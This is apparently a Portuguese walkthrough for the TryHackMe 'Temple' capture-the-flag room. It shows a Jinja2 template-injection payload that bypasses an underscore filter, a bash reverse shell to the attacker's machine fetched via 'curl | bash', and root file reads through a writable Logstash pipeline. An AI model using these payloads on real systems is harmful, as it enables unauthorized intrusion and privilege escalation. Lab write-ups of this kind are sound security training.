# Temple - guia de resolução

Sala: [Temple](https://tryhackme.com/room/temple) · Tipo: Challenge · Dificuldade: Hard

Use uma Kali local conectada à VPN do TryHackMe e inicie somente a Lab Machine. Substitua `<IP>` e `<KALI_IP>` pelos endereços atuais. A aplicação relevante usa a porta 61337.

## 1. Descobrir o cadastro de desenvolvimento

```bash
nmap -Pn -sC -sV -p 7,21,22,23,80,61337 <IP>
feroxbuster -u "http://<IP>:61337/temporary/dev/" \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

O diretório `/temporary` responde 403, mas seus caminhos filhos podem ser acessados diretamente. Teste `/temporary/dev/` e enumere esse caminho para encontrar `/temporary/dev/newacc`. Cadastre uma conta de teste e entre no painel. O nome de usuário é exibido na área **Account** por um template Jinja2. Teste inicialmente `{{7*7}}` como nome da conta e veja se o painel mostra o resultado da expressão.

## 2. Executar comandos pelo template

O filtro de entrada bloqueia alguns caracteres, incluindo sublinhado. O acesso por `attr` e escapes hexadecimais `\x5f` permite alcançar os globais do Flask e `os.popen` sem inserir esses caracteres literalmente no nome da conta:

```text
{{request|attr("application")|attr("\x5f\x5fglobals\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fbuiltins\x5f\x5f")|attr("\x5f\x5fgetitem\x5f\x5f")("\x5f\x5fimport\x5f\x5f")("os")|attr("popen")("id")|attr("read")()}}
```

Cadastre outra conta com esse nome, autentique-se e confira o `id` renderizado. Para obter um shell estável, salve na Kali `shell.sh` com uma conexão reversa e sirva o arquivo. Execute os dois últimos comandos abaixo em **terminais separados**, pois ambos aguardam conexões:

```bash
cat > shell.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/<KALI_IP>/4444 0>&1
EOF
python3 -m http.server 9000
nc -lvnp 4444
```

No payload Jinja2 acima, troque `id` por `curl http://<KALI_IP>:9000/shell.sh | bash`. Cadastre a nova conta e acesse a página que renderiza o nome. O shell resultante pertence a `bill`.

```bash
id
cat /home/bill/flag1.txt
```

Resposta: `736...`

## 3. Ler o segundo arquivo pelo Logstash

O processo Logstash roda como root. Confira o pipeline e o recarregamento automático antes de alterar sua configuração:

```bash
ps aux | grep '[l]ogstash'
cat /etc/logstash/pipelines.yml
grep config.reload.automatic /etc/logstash/logstash.yml
ls -l /etc/logstash/conf.d/*.conf
```

O pipeline inclui `/etc/logstash/conf.d/logstash-sample.conf`, que `bill` pode alterar. Guarde a configuração original em `/tmp` e substitua o conteúdo por um pipeline que execute uma leitura pontual de `/root/flag2.txt` e grave o resultado em `/tmp/temple-output.log`:

```bash
cp /etc/logstash/conf.d/logstash-sample.conf /tmp/logstash-sample.conf.bak
cat > /etc/logstash/conf.d/logstash-sample.conf <<'EOF'
input {
  exec {
    command => "cat /root/flag2.txt"
    interval => 30
  }
}
output {
  file {
    path => "/tmp/temple-output.log"
    codec => rubydebug
  }
}
EOF
```

O recarregamento automático ativa o novo pipeline; examine `/tmp/temple-output.log` após a execução e copie o valor de `message`. Restaure `logstash-sample.conf` e remova os arquivos temporários do laboratório ao terminar.

Resposta: `f62...`

## Perguntas e respostas mascaradas

| # | Pergunta | Resposta mascarada |
| --- | --- | --- |
| 1 | Find flag1.txt | `736...` |
| 2 | Find flag2.txt | `f62...` |

## Arquivos auxiliares

`shell.sh` é gerado durante o exercício pelo bloco de comandos acima. Nenhum arquivo auxiliar fixo do repositório é necessário.
